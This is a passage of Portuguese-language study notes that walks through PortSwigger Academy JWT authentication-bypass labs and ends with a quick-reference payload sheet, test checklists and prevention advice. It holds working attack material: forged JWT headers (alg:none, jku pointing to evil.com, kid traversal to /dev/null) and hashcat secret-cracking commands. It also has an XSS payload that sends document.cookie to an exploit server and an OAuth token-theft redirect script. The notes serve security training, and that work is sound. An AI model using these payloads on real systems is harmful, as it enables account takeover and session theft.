# Saída: valores candidatos de 'n' e chaves públicas em formato X.509 e PKCS1
```

---

## 3.4 LABS DE JWT — Passo a Passo Completo

---

### LAB JWT 1 — JWT Authentication Bypass via Unverified Signature
**Nível**: Apprentice  
**URL**: `/web-security/jwt/lab-jwt-authentication-bypass-via-unverified-signature`

**Objetivo**: Modificar o JWT para acessar `/admin` e deletar Carlos.

**Vulnerabilidade**: O servidor não valida a assinatura do JWT — apenas decodifica e usa.

**Passos**:
1. Fazer login com `wiener:peter`
2. Localizar cookie de sessão JWT no histórico do Burp
3. Enviar `GET /my-account` ao Repeater e alterar path para `/admin`
4. Na aba JWT do Repeater (com JWT Editor instalado), editar o payload:
   ```json
   {"sub": "administrator"}
   ```
5. Enviar sem alterar a assinatura — o servidor aceita
6. Localizar `/admin/delete?username=carlos` na resposta e executar

**Ferramentas**: Burp Suite + JWT Editor Extension

---

### LAB JWT 2 — JWT Authentication Bypass via Flawed Signature Verification
**Nível**: Apprentice  
**URL**: `/web-security/jwt/lab-jwt-authentication-bypass-via-flawed-signature-verification`

**Objetivo**: Usar `alg:none` para forjar JWT sem assinatura.

**Vulnerabilidade**: O servidor aceita tokens com algoritmo `none` (sem assinatura).

**Passos**:
1. Fazer login com `wiener:peter`
2. Capturar JWT do cookie de sessão
3. Editar o header JWT:
   ```json
   {"alg": "none", "typ": "JWT"}
   ```
4. Editar o payload:
   ```json
   {"sub": "administrator"}
   ```
5. Remover a assinatura, mantendo o ponto final:
   ```
   BASE64(header).BASE64(payload).
   ```
6. Usar token modificado para acessar `/admin`
7. Deletar Carlos via `/admin/delete?username=carlos`

**Payload final**:
```
eyJhbGciOiJub25lIiwidHlwIjoiSldUIn0.eyJzdWIiOiJhZG1pbmlzdHJhdG9yIiwuLi59.
```

**Ferramentas**: Burp Suite + JWT Editor Extension (ou decoder manual)

---

### LAB JWT 3 — JWT Authentication Bypass via Weak Signing Secret
**Nível**: Practitioner  
**URL**: `/web-security/jwt/lab-jwt-authentication-bypass-via-weak-signing-secret`

**Objetivo**: Crackear o secret HS256 com hashcat e forjar JWT administrativo.

**Vulnerabilidade**: A chave secreta do HMAC é fraca e está em wordlists públicas.

**Passos**:
1. Fazer login com `wiener:peter` e capturar o JWT do cookie
2. Usar hashcat para crackear:
   ```bash
   hashcat -a 0 -m 16500 JWT_TOKEN_COMPLETO /usr/share/wordlists/rockyou.txt
   # Ou com wordlist de secrets JWT:
   hashcat -a 0 -m 16500 JWT_TOKEN_COMPLETO jwt-secrets.txt
   ```
3. Identificar o secret (ex.: `secret1`)
4. Usar jwt.io ou JWT Editor para criar novo token assinado:
   - Header: `{"alg": "HS256"}`
   - Payload: `{"sub": "administrator"}`
   - Assinar com o secret descoberto
5. Usar o token forjado para acessar `/admin`
6. Deletar Carlos

**Ferramentas**: hashcat, Burp Suite + JWT Editor Extension, jwt.io

---

### LAB JWT 4 — JWT Authentication Bypass via JWK Header Injection
**Nível**: Practitioner  
**URL**: `/web-security/jwt/lab-jwt-authentication-bypass-via-jwk-header-injection`

**Objetivo**: Embedar chave pública própria no header `jwk` para forjar JWT.

**Vulnerabilidade**: O servidor usa qualquer chave embedida no parâmetro `jwk` sem validar origem.

**Passos**:
1. Instalar JWT Editor Extension no Burp
2. Fazer login com `wiener:peter`
3. Na aba JWT Editor Keys: gerar novo par de chaves RSA (2048 bits)
4. Capturar `GET /my-account` e enviar ao Repeater
5. Alterar path para `/admin`
6. Na aba "JSON Web Token" do Repeater, editar payload:
   ```json
   {"sub": "administrator"}
   ```
7. Clicar em "Attack" > "Embedded JWK" — o JWT Editor assina com a chave gerada e embeda a chave pública no header
8. Enviar requisição — o servidor usa a chave embedida para verificar
9. Executar `/admin/delete?username=carlos`

**Header resultante**:
```json
{
  "alg": "RS256",
  "jwk": {
    "kty": "RSA",
    "e": "AQAB",
    "kid": "GERADO_PELO_ATACANTE",
    "n": "CHAVE_PUBLICA"
  }
}
```

**Ferramentas**: Burp Suite + JWT Editor Extension

---

### LAB JWT 5 — JWT Authentication Bypass via JKU Header Injection
**Nível**: Practitioner  
**URL**: `/web-security/jwt/lab-jwt-authentication-bypass-via-jku-header-injection`

**Objetivo**: Hospedar JWK Set malicioso no exploit server e apontar `jku` para ele.

**Vulnerabilidade**: O servidor busca a chave pública na URL especificada em `jku` sem validar domínio.

**Passos**:
1. Instalar JWT Editor Extension e gerar par de chaves RSA
2. Fazer login com `wiener:peter` e capturar JWT
3. Copiar a chave pública gerada como JWK
4. Criar no exploit server o arquivo com JWK Set:
   ```json
   {
     "keys": [
       {
         "kty": "RSA",
         "e": "AQAB",
         "kid": "KID_DA_CHAVE_GERADA",
         "n": "CHAVE_PUBLICA_N"
       }
     ]
   }
   ```
5. Publicar em `https://exploit-server.net/jwks.json`
6. Modificar o header JWT:
   ```json
   {
     "alg": "RS256",
     "kid": "KID_DA_CHAVE_GERADA",
     "jku": "https://exploit-server.net/jwks.json"
   }
   ```
7. Modificar payload `"sub": "administrator"`
8. Assinar com a chave RSA privada gerada
9. Acessar `/admin` e deletar Carlos

**Ferramentas**: Burp Suite + JWT Editor Extension, Exploit Server

---

### LAB JWT 6 — JWT Authentication Bypass via KID Header Path Traversal
**Nível**: Practitioner  
**URL**: `/web-security/jwt/lab-jwt-authentication-bypass-via-kid-header-path-traversal`

**Objetivo**: Usar path traversal no `kid` para apontar para `/dev/null` e assinar com chave nula.

**Vulnerabilidade**: O parâmetro `kid` é usado para localizar a chave no filesystem sem sanitização.

**Passos**:
1. Instalar JWT Editor Extension e fazer login com `wiener:peter`
2. Capturar JWT e enviar ao Repeater
3. Na aba JWT Editor Keys: gerar nova chave simétrica
4. Editar a chave gerada e substituir o valor `k` por `AA==` (null byte em Base64)
5. Modificar o header JWT:
   ```json
   {
     "kid": "../../../../../../../dev/null",
     "alg": "HS256"
   }
   ```
6. Modificar payload:
   ```json
   {"sub": "administrator"}
   ```
7. Assinar com a chave simétrica de null byte
8. `/dev/null` retorna conteúdo vazio, então o servidor assina com string vazia — correspondendo à chave criada
9. Acessar `/admin` e deletar Carlos

**Chave simétrica (k)**:
```
AA==
```

**Ferramentas**: Burp Suite + JWT Editor Extension

---

### LAB JWT 7 — JWT Authentication Bypass via Algorithm Confusion
**Nível**: Expert  
**URL**: `/web-security/jwt/algorithm-confusion/lab-jwt-authentication-bypass-via-algorithm-confusion`

**Objetivo**: Explorar algorithm confusion para forjar JWT assinado com HS256 usando a chave pública RS256 do servidor.

**Vulnerabilidade**: A implementação não restringe o algoritmo aceito — aceita HS256 usando a chave pública como secret.

**Passos**:

**Parte 1 — Obter a chave pública do servidor**:
1. Acessar `/jwks.json` no navegador e copiar o objeto JWK

**Parte 2 — Gerar chave de assinatura maliciosa**:
2. No JWT Editor Keys, criar nova chave RSA e colar o JWK copiado (para ter o objeto da chave do servidor)
3. Clicar em "Copy Public Key as PEM"
4. Codificar o PEM em Base64 usando o Decoder do Burp
5. Criar nova chave simétrica no JWT Editor e substituir o valor `k` pelo PEM em Base64

**Parte 3 — Forjar e assinar o JWT**:
6. Capturar JWT de `GET /my-account` e enviar ao Repeater
7. Alterar path para `/admin`
8. Na aba JSON Web Token, modificar:
   ```json
   // Header
   {"alg": "HS256"}
   // Payload
   {"sub": "administrator"}
   ```
9. Assinar com a chave simétrica criada (PEM como secret)
10. Enviar e acessar o painel admin
11. Deletar Carlos via `/admin/delete?username=carlos`

**Como funciona**:
```
Servidor espera: verify(token, publicKey)  [RS256]
Recebe:          verify(token, publicKey)  [HS256]
Biblioteca usa:  HMAC(token, publicKey) == assinatura  ← SUCESSO
```

**Ferramentas**: Burp Suite + JWT Editor Extension, Decoder

---

### LAB JWT 8 — JWT Authentication Bypass via Algorithm Confusion Without Exposed Key
**Nível**: Expert  
**URL**: `/web-security/jwt/algorithm-confusion/lab-jwt-authentication-bypass-via-algorithm-confusion-with-no-exposed-key`

**Objetivo**: Derivar matematicamente a chave pública a partir de dois JWTs válidos e usar algorithm confusion.

**Vulnerabilidade**: Mesmo sem endpoint `/jwks.json`, a chave pública RSA pode ser recuperada de dois tokens assinados com a mesma chave privada.

**Passos**:

**Parte 1 — Coletar dois tokens**:
1. Fazer login com `wiener:peter` e capturar o cookie JWT (Token 1)
2. Fazer logout e login novamente, capturar novo JWT (Token 2)

**Parte 2 — Recuperar a chave pública**:
3. Executar a ferramenta `sig2n` do PortSwigger:
   ```bash
   docker run --rm -it portswigger/sig2n TOKEN_1 TOKEN_2
   ```
4. A ferramenta gera valores candidatos de `n` e chaves em formatos X.509 e PKCS1
5. Testar cada chave substituindo no cookie e acessando `/my-account`
6. A chave que retorna `200` é a correta

**Parte 3 — Configurar e forjar**:
7. Copiar o valor `n` correto para o JWT Editor Keys (criar chave simétrica com valor k = base64 do X.509)
8. Modificar JWT:
   - Header: `{"alg": "HS256"}`
   - Payload: `{"sub": "administrator"}`
9. Assinar com a chave simétrica derivada
10. Acessar `/admin` e deletar Carlos

**Comando Docker**:
```bash
docker run --rm -it portswigger/sig2n \
  eyJhbGciOiJSUzI1NiJ9.eyJzdWIiOiJ3aWVuZXIifQ.ASSINATURA_1 \
  eyJhbGciOiJSUzI1NiJ9.eyJzdWIiOiJ3aWVuZXIifQ.ASSINATURA_2
```

**Ferramentas**: Docker, Burp Suite + JWT Editor Extension

---

---

# PARTE 4 — REFERÊNCIA RÁPIDA

## 4.1 Tabela de Labs por Técnica

| Lab | Técnica Principal | Ferramenta Chave | Nível |
|-----|------------------|-----------------|-------|
| Auth 1 | Username enum via mensagem diferente | Burp Intruder Sniper | Apprentice |
| Auth 2 | 2FA bypass direto por URL | Navegador | Apprentice |
| Auth 3 | Password reset sem validar token | Burp Repeater | Apprentice |
| Auth 4 | Username enum via mensagem sutil | Intruder + Grep Extract | Practitioner |
| Auth 5 | Username enum via timing | Intruder Pitchfork + X-Forwarded-For | Practitioner |
| Auth 6 | Brute force com reset intercalado | Intruder Pitchfork | Practitioner |
| Auth 7 | Username enum via account lock | Intruder Cluster Bomb | Practitioner |
| Auth 8 | 2FA broken logic (parâmetro `verify`) | Repeater + Intruder | Practitioner |
| Auth 9 | Brute force cookie stay-logged-in | Intruder + payload processing | Practitioner |
| Auth 10 | XSS + cookie cracking offline | XSS + hashcat | Practitioner |
| Auth 11 | Password reset poisoning via middleware | Repeater + X-Forwarded-Host | Practitioner |
| Auth 12 | Brute force via password change | Intruder + Grep Match | Practitioner |
| OAuth 1 | Bypass implicit flow | Repeater | Apprentice |
| OAuth 2 | CSRF via ausência de state | Exploit Server + iframe | Practitioner |
| OAuth 3 | redirect_uri sem validação | Exploit Server + iframe | Practitioner |
| OAuth 4 | redirect_uri + open redirect encadeados | Exploit Server + JS | Practitioner |
| OAuth 5 | redirect_uri + postMessage wildcard | Exploit Server + iframe | Expert |
| JWT 1 | Assinatura não verificada | JWT Editor | Apprentice |
| JWT 2 | alg:none bypass | JWT Editor / manual | Apprentice |
| JWT 3 | Brute force de secret HS256 | hashcat | Practitioner |
| JWT 4 | JWK header injection | JWT Editor (Embedded JWK) | Practitioner |
| JWT 5 | JKU header injection | JWT Editor + Exploit Server | Practitioner |
| JWT 6 | KID path traversal + /dev/null | JWT Editor | Practitioner |
| JWT 7 | Algorithm confusion (RS256→HS256) | JWT Editor + Decoder | Expert |
| JWT 8 | Algorithm confusion sem chave exposta | Docker sig2n + JWT Editor | Expert |

---

## 4.2 Payloads de Referência Rápida

### Headers HTTP de Bypass

```http
# Bypassar rate limiting por IP
X-Forwarded-For: 1.2.3.4
X-Real-IP: 1.2.3.4
X-Remote-IP: 1.2.3.4
X-Remote-Addr: 1.2.3.4
True-Client-IP: 1.2.3.4

# Password reset poisoning
X-Forwarded-Host: evil-attacker.net
X-Host: evil-attacker.net
```

### Payloads JWT

```json
// alg:none
{"alg":"none","typ":"JWT"}

// Header JWK injection
{"alg":"RS256","jwk":{"kty":"RSA","e":"AQAB","n":"CHAVE","kid":"ID"}}

// Header JKU injection
{"alg":"RS256","jku":"https://evil.com/jwks.json","kid":"ID"}

// KID path traversal
{"kid":"../../../../dev/null","alg":"HS256"}

// Algorithm confusion
{"alg":"HS256","typ":"JWT"}
```

### Payload XSS para roubo de cookie

```javascript
<script>document.location='https://EXPLOIT-SERVER.net/log?c='+document.cookie</script>
```

### Payload OAuth para roubo de token (fragmento URL)

```javascript
<script>
if (!document.location.hash) {
  window.location = 'https://oauth-SERVER/auth?client_id=ID&redirect_uri=https://LAB/oauth-callback/../post/next?path=https://EXPLOIT-SERVER/exploit&response_type=token&scope=openid%20profile%20email'
} else {
  window.location = '/?'+document.location.hash.substr(1)
}
</script>
```

---

## 4.3 Fluxo de Teste JWT

```
1. Decodificar → Base64URL decode de header e payload
2. Verificar algoritmo → alg: none? HS256 com secret fraco? RS256?
3. Testar alg:none → remover assinatura e alterar alg
4. Brute force secret → hashcat -m 16500
5. Verificar endpoints → /jwks.json, /.well-known/openid-configuration
6. Testar JWK injection → Embedded JWK attack
7. Testar JKU injection → hospedar JWK Set externo
8. Testar KID → path traversal, SQL injection
9. Algorithm confusion → publicKey como HMAC secret
```

## 4.4 Fluxo de Teste OAuth

```
1. Identificar → "Login com Google/Facebook", parâmetros client_id, redirect_uri
2. Verificar state → ausência permite CSRF
3. Testar redirect_uri → valores arbitrários, path traversal, poluição de parâmetros
4. Checar implicit flow → manipulação de POST /authenticate
5. Buscar open redirects → encadear com redirect_uri vulnerável
6. Checar postMessage → listeners com origin *
7. Verificar registro → email sem verificação no OAuth provider
8. Scope upgrade → adicionar scopes no token exchange
```

## 4.5 Fluxo de Teste de Autenticação

```
1. Username enumeration → mensagens de erro, timing, account lock
2. Brute force proteção → bloqueio, rate limiting, X-Forwarded-For
3. 2FA → bypass direto, parâmetro verify, brute force com macro
4. Stay-logged-in → estrutura do cookie (Base64, hash MD5/SHA1)
5. Password reset → token previsível, validação ausente, header poisoning
6. Password change → mensagens de erro diferentes
```

---

## 4.6 Prevenção

### Autenticação
- Mensagens de erro genéricas e idênticas para usuário inválido e senha errada
- Tempos de resposta consistentes (independente do usuário existir)
- Rate limiting multi-camada (IP + username + CAPTCHA)
- Tokens de reset de alta entropia com expiração curta (15 minutos)
- Validar token de reset tanto na solicitação quanto na submissão
- Cookies de sessão com `HttpOnly`, `Secure`, `SameSite=Strict`

### OAuth
- Exigir e validar parâmetro `state` vinculado à sessão
- Whitelist estrita de `redirect_uri` com comparação exata
- Validar `redirect_uri` também no token exchange (back-channel)
- Verificar correlação entre access token e dados de usuário submetidos
- Verificar email e identidade no registro do OAuth provider

### JWT
- Usar `verify()`, nunca `decode()` para processar tokens
- Rejeitar explicitamente algoritmo `none`
- Whitelist de algoritmos aceitos (ex.: apenas RS256)
- Whitelist estrita de domínios para o parâmetro `jku`
- Sanitizar o parâmetro `kid` (prevenir path traversal e SQL injection)
- Usar chaves simétricas longas e aleatórias (mínimo 256 bits para HS256)
- Implementar expiração curta (`exp`) e revogação no logout

---

## 4.7 Recursos e Referências

- [Authentication — PortSwigger Academy](https://portswigger.net/web-security/authentication)
- [Password-based Authentication](https://portswigger.net/web-security/authentication/password-based)
- [Multi-Factor Authentication](https://portswigger.net/web-security/authentication/multi-factor)
- [Other Authentication Mechanisms](https://portswigger.net/web-security/authentication/other-mechanisms)
- [OAuth 2.0 Vulnerabilities](https://portswigger.net/web-security/oauth)
- [OAuth Grant Types](https://portswigger.net/web-security/oauth/grant-types)
- [JWT Attacks](https://portswigger.net/web-security/jwt)
- [Algorithm Confusion Attacks](https://portswigger.net/web-security/jwt/algorithm-confusion)
- [JWT Editor Extension (BApp Store)](https://portswigger.net/bappstore/26aaa5ded2f74beea19e2ed8345a93dd)
- [jwt_tool — ticarpi](https://github.com/ticarpi/jwt_tool)
- [jwt-secrets wordlist — wallarm](https://github.com/wallarm/jwt-secrets)
- [jwt.io — Debugger interativo](https://jwt.io)
- [hashcat — modo 16500](https://hashcat.net/wiki/doku.php?id=hashcat)
- [sig2n Docker — PortSwigger](https://hub.docker.com/r/portswigger/sig2n)

---

*Documentação criada para fins de pesquisa em segurança ofensiva e estudo para certificações (BSCP, OSCP). Uso ético e em ambientes autorizados.*
